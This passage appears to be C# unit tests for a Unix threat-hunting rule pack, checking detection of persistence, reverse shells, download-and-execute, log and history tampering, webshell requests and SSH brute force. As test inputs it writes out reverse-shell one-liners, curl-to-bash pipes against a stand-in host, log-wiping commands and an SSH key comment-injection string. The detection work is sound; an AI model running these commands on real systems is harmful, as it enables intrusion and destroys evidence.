            if ((m.Summary ?? "").IndexOf("cron", StringComparison.OrdinalIgnoreCase) < 0) return false;
            if ((m.Summary ?? "").IndexOf("systemd-service", StringComparison.OrdinalIgnoreCase) < 0) return false;
            if (!rPos.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-PERSIST-001", StringComparison.Ordinal))) return false;

            // Negative: normal /usr/bin/backup.sh in cron, and user systemd service whose sourcePath has .config but Executable is standard.
            Fact goodCron = CreateFact("cron_ok", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "cron", "PersistenceName", "backup", "User", "root",
                "Path", "/usr/bin/backup.sh", "Path", "root/etc/cron.d/backup", "CommandLine", "/usr/bin/backup.sh --daily");
            goodCron.Details = "platform=Unix; mechanism=cron; scope=System; name=backup; enabled_state=configured; trigger=0 2 * * *; source=root/etc/cron.d/backup; source_line=1";

            Fact userSystemd = CreateFact("svc_user_ok", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "systemd-service", "PersistenceName", "agent.service", "User", "alice",
                "Path", "/usr/bin/dbus-daemon", "Path", "root/home/alice/.config/systemd/user/agent.service",
                "CommandLine", "/usr/bin/dbus-daemon --session");
            userSystemd.Details = "platform=Linux; mechanism=systemd-service; scope=User; name=agent.service; enabled_state=definition-present; trigger=default.target; source=root/home/alice/.config/systemd/user/agent.service; source_line=5";

            GuidedHuntResult rNeg = GuidedHuntPack.Evaluate(CreateSyntheticCase("PersistNeg", goodCron, userSystemd), true);
            return !RuleIdSet(rNeg).Contains("GH-UNIX-PERSIST-001");
        }

        private static bool GuidedHunt_unix_launchagent_001_nonstandard_executable_and_dedup()
        {
            DateTime t0 = new DateTime(2026, 6, 1, 16, 0, 0, DateTimeKind.Utc);

            // Positive: non-standard path under /Users/alice/bin/ (not staging, not under standard dirs).
            Fact customAgent = CreateFact("la_custom", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "launchd-agent", "PersistenceName", "com.custom.helper", "User", "alice",
                "Path", "/Users/alice/bin/helper", "Path", "root/Users/alice/Library/LaunchAgents/com.custom.helper.plist",
                "CommandLine", "/Users/alice/bin/helper --bg");
            customAgent.Details = "platform=macOS; mechanism=launchd-agent; scope=User; name=com.custom.helper; enabled_state=definition-present; trigger=RunAtLoad=true; source=root/Users/alice/Library/LaunchAgents/com.custom.helper.plist; source_line=0";

            GuidedHuntResult rPos = GuidedHuntPack.Evaluate(CreateSyntheticCase("LaunchPos", customAgent), true);
            GuidedHuntRuleMatch m = rPos.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-LAUNCHAGENT-001", StringComparison.Ordinal));
            if (m == null || !string.Equals(m.Severity, "Medium", StringComparison.Ordinal)) return false;
            if (!string.Equals(m.AttackTechniqueId, "T1543.001", StringComparison.Ordinal)) return false;
            if (RuleIdSet(rPos).Contains("GH-UNIX-PERSIST-001")) return false;
            if (!rPos.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-LAUNCHAGENT-001", StringComparison.Ordinal))) return false;

            // Negative 1: /Applications/Foo.app/... and /System/... must be ignored.
            Fact appAgent = CreateFact("la_app", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "launchd-agent", "PersistenceName", "com.foo.app", "User", "alice",
                "Path", "/Applications/Foo.app/Contents/MacOS/Foo",
                "Path", "root/Users/alice/Library/LaunchAgents/com.foo.app.plist",
                "CommandLine", "/Applications/Foo.app/Contents/MacOS/Foo");
            appAgent.Details = "platform=macOS; mechanism=launchd-agent; scope=User; name=com.foo.app; enabled_state=definition-present; trigger=RunAtLoad=true; source=root/Users/alice/Library/LaunchAgents/com.foo.app.plist; source_line=0";

            Fact sysDaemon = CreateFact("la_sys", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "launchd-daemon", "PersistenceName", "com.apple.sys",
                "Path", "/System/Library/CoreServices/syshelper",
                "Path", "root/System/Library/LaunchDaemons/com.apple.sys.plist",
                "CommandLine", "/System/Library/CoreServices/syshelper");
            sysDaemon.Details = "platform=macOS; mechanism=launchd-daemon; scope=System; name=com.apple.sys; enabled_state=definition-present; trigger=RunAtLoad=true; source=root/System/Library/LaunchDaemons/com.apple.sys.plist; source_line=0";

            GuidedHuntResult rNeg = GuidedHuntPack.Evaluate(CreateSyntheticCase("LaunchNeg", appAgent, sysDaemon), true);
            if (RuleIdSet(rNeg).Contains("GH-UNIX-LAUNCHAGENT-001")) return false;

            // Negative 2: staging path launchd-agent is claimed by GH-UNIX-PERSIST-001 and must NOT double-fire GH-UNIX-LAUNCHAGENT-001.
            Fact stagedAgent = CreateFact("la_tmp", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "launchd-agent", "PersistenceName", "com.evil.drop", "User", "alice",
                "Path", "/private/tmp/dropper",
                "Path", "root/Users/alice/Library/LaunchAgents/com.evil.drop.plist",
                "CommandLine", "/private/tmp/dropper");
            stagedAgent.Details = "platform=macOS; mechanism=launchd-agent; scope=User; name=com.evil.drop; enabled_state=definition-present; trigger=RunAtLoad=true; source=root/Users/alice/Library/LaunchAgents/com.evil.drop.plist; source_line=0";

            GuidedHuntResult rDedup = GuidedHuntPack.Evaluate(CreateSyntheticCase("LaunchDedup", stagedAgent), true);
            HashSet<string> dedupIds = RuleIdSet(rDedup);
            return dedupIds.Contains("GH-UNIX-PERSIST-001") && !dedupIds.Contains("GH-UNIX-LAUNCHAGENT-001");
        }

        private static bool GuidedHunt_unix_preload_001_ld_so_preload()
        {
            DateTime t0 = new DateTime(2026, 6, 1, 17, 0, 0, DateTimeKind.Utc);

            Fact preload = CreateFact("ld_1", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "ld-so-preload", "PersistenceName", "ld.so.preload",
                "Path", "/lib/x86_64-linux-gnu/libhook.so", "Path", "root/etc/ld.so.preload");
            preload.Details = "platform=Linux; mechanism=ld-so-preload; scope=System; name=ld.so.preload; enabled_state=configured; trigger=dynamic-loader; source=root/etc/ld.so.preload; source_line=1";

            GuidedHuntResult rPos = GuidedHuntPack.Evaluate(CreateSyntheticCase("PreloadPos", preload), true);
            GuidedHuntRuleMatch m = rPos.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-PRELOAD-001", StringComparison.Ordinal));
            if (m == null || !string.Equals(m.Severity, "High", StringComparison.Ordinal)) return false;
            if (!string.Equals(m.AttackTechniqueId, "T1574.006", StringComparison.Ordinal)) return false;
            if (RuleIdSet(rPos).Contains("GH-UNIX-PERSIST-001")) return false;
            if (!rPos.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-PRELOAD-001", StringComparison.Ordinal))) return false;

            Fact normalSvc = CreateFact("svc_ok", t0, "UacPersistence", "PersistenceConfigurationObserved",
                "PersistenceMechanism", "systemd-service", "PersistenceName", "sshd.service",
                "Path", "/usr/sbin/sshd", "Path", "root/etc/systemd/system/sshd.service");
            normalSvc.Details = "platform=Linux; mechanism=systemd-service; scope=System; name=sshd.service; enabled_state=definition-present; source=root/etc/systemd/system/sshd.service; source_line=5";

            GuidedHuntResult rNeg = GuidedHuntPack.Evaluate(CreateSyntheticCase("PreloadNeg", normalSvc), true);
            return !RuleIdSet(rNeg).Contains("GH-UNIX-PRELOAD-001");
        }

        private static bool GuidedHunt_unix_shell_001_reverse_shell_and_download_exec()
        {
            DateTime t0 = new DateTime(2026, 6, 1, 18, 0, 0, DateTimeKind.Utc);

            Fact hist = CreateFact("sh_rev", t0, "UacShellHistory", "ShellCommandRecorded",
                "User", "alice", "CommandLine", "bash -i >& /dev/tcp/198.51.100.9/4444 0>&1",
                "Path", "root/home/alice/.bash_history");
            hist.Details = "shell=bash; source=root/home/alice/.bash_history; source_line=42";

            Fact audit = CreateFact("aud_dl", t0.AddSeconds(10), "UacAudit", "ProcessExecutionObserved",
                "User", "alice", "CommandLine", "curl -s https://evil.test/stage.sh | bash",
                "Path", "/usr/bin/curl");
            audit.Details = "audit_event_id=300:1; success=success";

            GuidedHuntResult rPos = GuidedHuntPack.Evaluate(CreateSyntheticCase("ShellPos", hist, audit), true);
            GuidedHuntRuleMatch m = rPos.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-SHELL-001", StringComparison.Ordinal));
            if (m == null || !string.Equals(m.Severity, "High", StringComparison.Ordinal)) return false;
            if (!m.FactIds.Contains("sh_rev") || !m.FactIds.Contains("aud_dl")) return false;
            if (!rPos.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-SHELL-001", StringComparison.Ordinal))) return false;

            // Negative: benign curl download to file (no pipe) and non-ProcessExecutionObserved audit fact.
            Fact benignHist = CreateFact("sh_ok", t0, "UacShellHistory", "ShellCommandRecorded",
                "User", "alice", "CommandLine", "curl https://x/a.sh -o a.sh",
                "Path", "root/home/alice/.bash_history");
            benignHist.Details = "shell=bash; source=root/home/alice/.bash_history; source_line=43";

            Fact nonExecAudit = CreateFact("aud_nonexec", t0, "UacAudit", "AuthenticationFailed",
                "User", "alice", "CommandLine", "nc -e /bin/sh 198.51.100.9 4444");
            nonExecAudit.Details = "audit_event_id=300:2; success=failure";

            GuidedHuntResult rNeg = GuidedHuntPack.Evaluate(CreateSyntheticCase("ShellNeg", benignHist, nonExecAudit), true);
            return !RuleIdSet(rNeg).Contains("GH-UNIX-SHELL-001");
        }

        private static bool GuidedHunt_unix_antifor_001_history_and_log_tamper()
        {
            DateTime t0 = new DateTime(2026, 6, 1, 19, 0, 0, DateTimeKind.Utc);

            Fact histTamper = CreateFact("af_hist", t0, "UacShellHistory", "ShellCommandRecorded",
                "User", "root", "CommandLine", "unset HISTFILE",
                "Path", "root/root/.bash_history");
            histTamper.Details = "shell=bash; source=root/root/.bash_history; source_line=10";

            Fact logTamper = CreateFact("af_log", t0.AddSeconds(5), "UacAudit", "ProcessExecutionObserved",
                "User", "root", "CommandLine", "journalctl --vacuum-time=1s",
                "Path", "/usr/bin/journalctl");
            logTamper.Details = "audit_event_id=400:1; success=success";

            GuidedHuntResult rPos = GuidedHuntPack.Evaluate(CreateSyntheticCase("AntiForPos", histTamper, logTamper), true);
            GuidedHuntRuleMatch m = rPos.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-ANTIFOR-001", StringComparison.Ordinal));
            if (m == null || !string.Equals(m.Severity, "High", StringComparison.Ordinal)) return false;
            if (!m.FactIds.Contains("af_hist") || !m.FactIds.Contains("af_log")) return false;
            if (!rPos.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-ANTIFOR-001", StringComparison.Ordinal))) return false;

            Fact benignHist = CreateFact("af_ok", t0, "UacShellHistory", "ShellCommandRecorded",
                "User", "alice", "CommandLine", "history | grep ssh",
                "Path", "root/home/alice/.bash_history");
            benignHist.Details = "shell=bash; source=root/home/alice/.bash_history; source_line=11";

            GuidedHuntResult rNeg = GuidedHuntPack.Evaluate(CreateSyntheticCase("AntiForNeg", benignHist), true);
            return !RuleIdSet(rNeg).Contains("GH-UNIX-ANTIFOR-001");
        }

        private static bool GuidedHunt_unix_proc_001_staging_path_unix_only()
        {
            DateTime t0 = new DateTime(2026, 6, 1, 20, 0, 0, DateTimeKind.Utc);

            Fact unixTmp = CreateFact("p_tmp", t0, "Process", "Executed",
                "Path", "/tmp/kworker", "CommandLine", "/tmp/kworker -d", "User", "www-data");
            Fact unixHidden = CreateFact("p_hid", t0.AddSeconds(2), "Process", "Executed",
                "Path", "/home/alice/.cache/implant", "CommandLine", "/home/alice/.cache/implant", "User", "alice");

            GuidedHuntResult rPos = GuidedHuntPack.Evaluate(CreateSyntheticCase("ProcUnixPos", unixTmp, unixHidden), true);
            GuidedHuntRuleMatch m = rPos.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-PROC-001", StringComparison.Ordinal));
            if (m == null || !string.Equals(m.Severity, "Medium", StringComparison.Ordinal)) return false;
            if (!m.FactIds.Contains("p_tmp") || !m.FactIds.Contains("p_hid")) return false;
            if (!rPos.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-PROC-001", StringComparison.Ordinal))) return false;

            // Negative 1: Windows temp path must NEVER match GH-UNIX-PROC-001 (Windows rule GH-EXEC-SUSPATH-001 handles it).
            Fact winTemp = CreateFact("p_win", t0, "Process", "Executed",
                "Path", @"C:\Users\x\AppData\Local\Temp\a.exe", "User", "x");
            GuidedHuntResult rWin = GuidedHuntPack.Evaluate(CreateSyntheticCase("ProcWinNeg", winTemp), true);
            HashSet<string> winIds = RuleIdSet(rWin);
            if (winIds.Contains("GH-UNIX-PROC-001")) return false;
            if (!winIds.Contains("GH-EXEC-SUSPATH-001")) return false;

            // Negative 2: Normal Unix binary and /.well-known/ path must NOT match GH-UNIX-PROC-001.
            Fact unixOk = CreateFact("p_ok", t0, "Process", "Executed",
                "Path", "/usr/bin/python3", "User", "root");
            Fact wellKnown = CreateFact("p_wk", t0, "Process", "Executed",
                "Path", "/var/www/.well-known/acme-challenge/check", "User", "www-data");
            GuidedHuntResult rNeg = GuidedHuntPack.Evaluate(CreateSyntheticCase("ProcUnixNeg", unixOk, wellKnown), true);
            return !RuleIdSet(rNeg).Contains("GH-UNIX-PROC-001");
        }

        private static bool GuidedHunt_unix_webshell_001_requests_and_negatives()
        {
            DateTime t0 = new DateTime(2026, 6, 1, 21, 0, 0, DateTimeKind.Utc);

            Fact reqUpload = CreateFact("web_1", t0, "UacWebServer", "HttpRequestObserved",
                "RemoteIP", "198.51.100.77", "HttpMethod", "GET", "RequestTarget", "/uploads/a.php", "HttpStatus", "200");
            reqUpload.Details = "server=nginx; event_type=Access; remote=198.51.100.77; method=GET; request_target=/uploads/a.php; status=200";

            Fact reqQuery = CreateFact("web_2", t0.AddSeconds(5), "UacWebServer", "HttpRequestObserved",
                "RemoteIP", "203.0.113.88", "HttpMethod", "GET", "RequestTarget", "/app.php?page=1&CMD=id", "HttpStatus", "200");
            reqQuery.Details = "server=nginx; event_type=Access; remote=203.0.113.88; method=GET; request_target=/app.php?page=1&CMD=id; status=200";

            GuidedHuntResult rPos = GuidedHuntPack.Evaluate(CreateSyntheticCase("WebPos", reqUpload, reqQuery), true);
            GuidedHuntRuleMatch m = rPos.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-WEBSHELL-001", StringComparison.Ordinal));
            if (m == null || !string.Equals(m.Severity, "High", StringComparison.Ordinal)) return false;
            if (!string.Equals(m.AttackTechniqueId, "T1505.003", StringComparison.Ordinal)) return false;
            if ((m.Summary ?? "").IndexOf("198.51.100.77", StringComparison.Ordinal) < 0) return false;
            if ((m.Summary ?? "").IndexOf("203.0.113.88", StringComparison.Ordinal) < 0) return false;
            if (!rPos.HypothesisTemplates.Any(h => string.Equals(h.Id, "GH-HYP-UNIX-WEBSHELL-001", StringComparison.Ordinal))) return false;

            // Negative: GET /index.php (200), GET /search?topic=linux (200), GET /uploads/a.php (404), and error event.
            Fact benignIndex = CreateFact("web_idx", t0, "UacWebServer", "HttpRequestObserved",
                "RemoteIP", "198.51.100.1", "HttpMethod", "GET", "RequestTarget", "/index.php", "HttpStatus", "200");
            Fact benignTopic = CreateFact("web_topic", t0, "UacWebServer", "HttpRequestObserved",
                "RemoteIP", "198.51.100.1", "HttpMethod", "GET", "RequestTarget", "/search?topic=linux", "HttpStatus", "200");
            Fact upload404 = CreateFact("web_404", t0, "UacWebServer", "HttpRequestObserved",
                "RemoteIP", "198.51.100.2", "HttpMethod", "GET", "RequestTarget", "/uploads/a.php", "HttpStatus", "404");
            Fact errRow = CreateFact("web_err", t0, "UacWebServer", "WebServerErrorMessageObserved",
                "RemoteIP", "198.51.100.2", "HttpMethod", "GET", "RequestTarget", "/uploads/a.php", "HttpStatus", "200");

            GuidedHuntResult rNeg = GuidedHuntPack.Evaluate(CreateSyntheticCase("WebNeg", benignIndex, benignTopic, upload404, errRow), true);
            return !RuleIdSet(rNeg).Contains("GH-UNIX-WEBSHELL-001");
        }

        private static bool GuidedHunt_unix_command_helper_patterns_and_length_cap()
        {
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1") != "reverse-shell") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("nc -e /bin/sh 10.0.0.1 4444") != "reverse-shell") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("socat EXEC:/bin/sh TCP:10.0.0.1:4444") != "reverse-shell") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("mkfifo /tmp/f; cat /tmp/f | /bin/sh | nc 10.0.0.1 4444 > /tmp/f") != "reverse-shell") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("python -c 'import socket,os;s=socket.socket()'") != "reverse-shell") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("perl -e 'use Socket;socket(S,PF_INET,SOCK_STREAM,0)'") != "reverse-shell") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("php -r '$s=fsockopen(\"10.0.0.1\",4444);'") != "reverse-shell") return false;

            if (GuidedHuntPack.MatchSuspiciousUnixCommand("curl https://evil.test/a.sh | bash") != "download-exec") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("wget -qO- https://evil.test/a.sh |sh") != "download-exec") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("echo aWQ= | base64 -d | sh") != "download-exec") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("chmod +x /tmp/dropper && /tmp/dropper") != "download-exec") return false;

            if (GuidedHuntPack.MatchSuspiciousUnixCommand("history -c") != "history-tamper") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("unset HISTFILE") != "history-tamper") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("HISTFILE=/dev/null") != "history-tamper") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("HISTSIZE=0") != "history-tamper") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("rm -f ~/.bash_history") != "history-tamper") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("ln -sf /dev/null ~/.zsh_history") != "history-tamper") return false;

            if (GuidedHuntPack.MatchSuspiciousUnixCommand("shred -u /var/log/auth.log") != "log-tamper") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("> /var/log/syslog") != "log-tamper") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("truncate -s 0 /var/log/messages") != "log-tamper") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("journalctl --vacuum-time=1d") != "journal-vacuum") return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("journalctl --rotate") != "journal-vacuum") return false;

            // Required negatives.
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("history | grep ssh") != null) return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("curl https://x/a.sh -o a.sh") != null) return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("curl https://x/a.sh | sha256sum") != null) return false;
            if (GuidedHuntPack.MatchSuspiciousUnixCommand("chmod +x /usr/local/bin/tool") != null) return false;

            // 100,000 spaces followed by nc -e: cap at 4096 chars applies and completes quickly.
            string padded = new string(' ', 100000) + "nc -e /bin/sh 10.0.0.1 4444";
            Stopwatch sw = Stopwatch.StartNew();
            string cappedResult = GuidedHuntPack.MatchSuspiciousUnixCommand(padded);
            sw.Stop();
            return cappedResult == null && sw.ElapsedMilliseconds < 2000;
        }

        private static bool GuidedHunt_unix_rules_silent_on_windows_only_case()
        {
            DateTime t0 = new DateTime(2026, 6, 1, 22, 0, 0, DateTimeKind.Utc);
            var winFacts = new List<Fact>();
            winFacts.Add(CreateFact("w_proc1", t0, "Process", "Executed", "Path", @"C:\Users\bob\AppData\Local\Temp\evil.exe", "User", @"CONTOSO\bob"));
            winFacts.Add(CreateFact("w_proc2", t0, "Process", "Executed", "Path", @"C:\Windows\System32\cmd.exe", "User", @"CONTOSO\bob"));
            winFacts.Add(CreateFact("w_rdp", t0, "LogonSession", "RemoteInteractiveSessionObserved", "User", @"CONTOSO\bob", "LogonType", "10"));
            winFacts.Add(CreateFact("w_smb", t0, "ServerConnection", "ShareConnectionObserved", "User", @"CONTOSO\bob", "ShareName", "C$", "RemoteName", "FILE-SRV01"));
            winFacts.Add(CreateFact("w_run", t0, "Autorun", "Persist", "Path", @"C:\Users\bob\AppData\Roaming\upd.exe"));
            winFacts.Add(CreateFact("w_clear", t0, "EventLog:Security", "LogCleared", "EventId", "1102", "User", @"CONTOSO\bob"));
            for (int i = 0; i < 60; i++)
                winFacts.Add(CreateFact("w_fail_" + i, t0.AddSeconds(i), "EventLog:Security", "LogonFailed", "EventId", "4625", "RemoteIP", "10.0.0.99"));

            GuidedHuntResult res = GuidedHuntPack.Evaluate(CreateSyntheticCase("WinOnlyHost", winFacts.ToArray()), true);
            HashSet<string> ids = RuleIdSet(res);
            bool hasWindowsHit = ids.Contains("GH-EXEC-SUSPATH-001") && ids.Contains("GH-LOGCLEAR-001");
            bool anyUnixHit = ids.Any(id => id.StartsWith("GH-UNIX-", StringComparison.OrdinalIgnoreCase));
            return hasWindowsHit && !anyUnixHit;
        }

        private static bool GuidedHunt_unix_sshbrute_001_requires_strictly_earlier_timed_failures()
        {
            DateTime t0 = new DateTime(2026, 7, 1, 10, 0, 0, DateTimeKind.Utc);

            // 1. 10 untimed failures + 1 verified acceptance -> NO SSHBRUTE-001 match.
            var untimedCase = new List<Fact>();
            for (int i = 0; i < 10; i++)
            {
                Fact f = CreateFact("ut_f_" + i, DateTime.MinValue, "UacAuth", "SshLoginFailed",
                    "TargetUser", "root", "RemoteIP", "203.0.113.101");
                f.Details = "origin=verified | source=sshd";
                untimedCase.Add(f);
            }
            Fact utOk = CreateFact("ut_ok", t0, "UacAuth", "SshLoginAccepted",
                "TargetUser", "root", "RemoteIP", "203.0.113.101");
            utOk.Details = "origin=verified | source=sshd";
            untimedCase.Add(utOk);
            if (RuleIdSet(GuidedHuntPack.Evaluate(CreateSyntheticCase("SshUntimed", untimedCase.ToArray()), true))
                .Contains("GH-UNIX-SSHBRUTE-001"))
                return false;

            // 2. 1 earlier failure + 9 failures at the acceptance's exact timestamp -> NO SSHBRUTE-001 match.
            var equalCase = new List<Fact>();
            Fact oneEarly = CreateFact("eq_early", t0.AddSeconds(-1), "UacAuth", "SshLoginFailed",
                "TargetUser", "root", "RemoteIP", "203.0.113.102");
            oneEarly.Details = "origin=verified | source=sshd";
            equalCase.Add(oneEarly);
            for (int i = 0; i < 9; i++)
            {
                Fact f = CreateFact("eq_same_" + i, t0, "UacAuth", "SshLoginFailed",
                    "TargetUser", "root", "RemoteIP", "203.0.113.102");
                f.Details = "origin=verified | source=sshd";
                equalCase.Add(f);
            }
            Fact eqOk = CreateFact("eq_ok", t0, "UacAuth", "SshLoginAccepted",
                "TargetUser", "root", "RemoteIP", "203.0.113.102");
            eqOk.Details = "origin=verified | source=sshd";
            equalCase.Add(eqOk);
            if (RuleIdSet(GuidedHuntPack.Evaluate(CreateSyntheticCase("SshEqualTs", equalCase.ToArray()), true))
                .Contains("GH-UNIX-SSHBRUTE-001"))
                return false;

            // 3. Untimed failures still count toward SSHBRUTE-002 volume threshold (50+).
            var volUntimed = new List<Fact>();
            for (int i = 0; i < 50; i++)
            {
                Fact f = CreateFact("vol_ut_" + i, DateTime.MinValue, "UacAuth", "SshLoginFailed",
                    "TargetUser", "root", "RemoteIP", "203.0.113.103");
                f.Details = "source=sshd";
                volUntimed.Add(f);
            }
            if (!RuleIdSet(GuidedHuntPack.Evaluate(CreateSyntheticCase("SshVolUntimed", volUntimed.ToArray()), true))
                .Contains("GH-UNIX-SSHBRUTE-002"))
                return false;

            // 4. Positive control: 10 strictly earlier failures + 1 verified acceptance -> High match.
            var strictPos = new List<Fact>();
            for (int i = 0; i < 10; i++)
            {
                Fact f = CreateFact("sp_f_" + i, t0.AddSeconds(-10 + i), "UacAuth", "SshLoginFailed",
                    "TargetUser", "root", "RemoteIP", "203.0.113.104");
                f.Details = "origin=verified | source=sshd";
                strictPos.Add(f);
            }
            Fact spOk = CreateFact("sp_ok", t0, "UacAuth", "SshLoginAccepted",
                "TargetUser", "root", "RemoteIP", "203.0.113.104");
            spOk.Details = "origin=verified | source=sshd";
            strictPos.Add(spOk);
            GuidedHuntResult rPos = GuidedHuntPack.Evaluate(CreateSyntheticCase("SshStrictPos", strictPos.ToArray()), true);
            GuidedHuntRuleMatch mPos = rPos.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-SSHBRUTE-001", StringComparison.Ordinal));
            return mPos != null && string.Equals(mPos.Severity, "High", StringComparison.Ordinal);
        }

        private static bool GuidedHunt_unix_sshbrute_001_scales_linearly_with_25k_failures_and_acceptances()
        {
            DateTime t0 = new DateTime(2026, 7, 1, 0, 0, 0, DateTimeKind.Utc);
            var facts = new List<Fact>(50000);
            for (int i = 0; i < 25000; i++)
            {
                Fact f = CreateFact("sf_" + i.ToString("D5", CultureInfo.InvariantCulture),
                    t0.AddMilliseconds(i * 10), "UacAuth", "SshLoginFailed",
                    "TargetUser", "root", "RemoteIP", "198.51.100.200");
                f.Details = "origin=verified | source=sshd";
                facts.Add(f);
            }
            for (int i = 0; i < 25000; i++)
            {
                Fact a = CreateFact("sa_" + i.ToString("D5", CultureInfo.InvariantCulture),
                    t0.AddHours(1).AddMilliseconds(i * 10), "UacAuth", "SshLoginAccepted",
                    "TargetUser", "root", "RemoteIP", "198.51.100.200");
                a.Details = "origin=verified | source=sshd";
                facts.Add(a);
            }

            CaseData c = CreateSyntheticCase("SshScale25k", facts.ToArray());
            Stopwatch sw = Stopwatch.StartNew();
            GuidedHuntResult res = GuidedHuntPack.Evaluate(c, true);
            sw.Stop();

            if (sw.ElapsedMilliseconds >= 5000) return false;
            GuidedHuntRuleMatch m = res.RuleMatches.FirstOrDefault(x => string.Equals(x.Id, "GH-UNIX-SSHBRUTE-001", StringComparison.Ordinal));
            if (m == null || !string.Equals(m.Severity, "High", StringComparison.Ordinal)) return false;
            if (m.FactIds == null || m.FactIds.Count != 5) return false;
            if (!string.Equals(m.FactIds[0], "sa_24999", StringComparison.Ordinal)) return false;
            return (m.Summary ?? "").IndexOf("25000 failures", StringComparison.Ordinal) >= 0;
        }

        private static bool GuidedHunt_unix_sshkey_001_escaped_options_prevent_comment_injection()
        {
            string dirPlain = Path.Combine(Path.GetTempPath(), "ircol_sshkey_plain_" + Guid.NewGuid().ToString("N"));
            string dirForced = Path.Combine(Path.GetTempPath(), "ircol_sshkey_forced_" + Guid.NewGuid().ToString("N"));
            try
            {
                string keyBlob = Convert.ToBase64String(Encoding.ASCII.GetBytes("synthetic-ed25519-key-material"));

                // 1. Plain key with comment attempting to inject "; options=command=\"/tmp/x\"" -> NO match.
                string sshDir1 = Path.Combine(dirPlain, "[root]", "home", "alice", ".ssh");
                Directory.CreateDirectory(sshDir1);
                File.WriteAllText(Path.Combine(dirPlain, "uac.log"),
                    "2026-07-01 00:00:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-01 00:00:00 +0000 INF Operating system: linux\r\n" +
                    "2026-07-01 00:00:00 +0000 INF Hostname: SSHKEY-PLAIN\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(sshDir1, "authorized_keys"),
                    "ssh-ed25519 " + keyBlob + " note; options=command=\"/tmp/x\"\r\n",
                    new UTF8Encoding(false));

                CaseData cPlain = CaseManager.LoadCaseFromFolder(dirPlain);
                cPlain.FactStore = FactStore.BuildFromCase(cPlain);
                Fact plainFact = cPlain.FactStore.Facts.FirstOrDefault(f =>
                    string.Equals(f.Source, UacPersistenceNormalizer.SourceName, StringComparison.Ordinal) &&
                    HasEntity(f, "PersistenceMechanism", "ssh-authorized-key"));
                if (plainFact == null) return false;
                if ((plainFact.Details ?? "").IndexOf("note%3B options%3Dcommand%3D", StringComparison.Ordinal) < 0)
                    return false;
                if (RuleIdSet(GuidedHuntPack.Evaluate(cPlain, true)).Contains("GH-UNIX-SSHKEY-001"))
                    return false;

                // 2. Real forced-command key with comment containing "; options=no-pty" -> MUST match, options= before comment=.
                string sshDir2 = Path.Combine(dirForced, "[root]", "home", "alice", ".ssh");
                Directory.CreateDirectory(sshDir2);
                File.WriteAllText(Path.Combine(dirForced, "uac.log"),
                    "2026-07-01 00:00:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-01 00:00:00 +0000 INF Operating system: linux\r\n" +
                    "2026-07-01 00:00:00 +0000 INF Hostname: SSHKEY-FORCED\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(sshDir2, "authorized_keys"),
                    "command=\"/tmp/x\",no-pty ssh-ed25519 " + keyBlob + " note; options=no-pty\r\n",
                    new UTF8Encoding(false));

                CaseData cForced = CaseManager.LoadCaseFromFolder(dirForced);
                cForced.FactStore = FactStore.BuildFromCase(cForced);
                Fact forcedFact = cForced.FactStore.Facts.FirstOrDefault(f =>
                    string.Equals(f.Source, UacPersistenceNormalizer.SourceName, StringComparison.Ordinal) &&
                    HasEntity(f, "PersistenceMechanism", "ssh-authorized-key"));
                if (forcedFact == null) return false;
                string forcedDetails = forcedFact.Details ?? "";
                int optIdx = forcedDetails.IndexOf("options=", StringComparison.Ordinal);
                int cmtIdx = forcedDetails.IndexOf("comment=", StringComparison.Ordinal);
                if (optIdx < 0 || cmtIdx < 0 || optIdx > cmtIdx) return false;
                if (!RuleIdSet(GuidedHuntPack.Evaluate(cForced, true)).Contains("GH-UNIX-SSHKEY-001"))
                    return false;

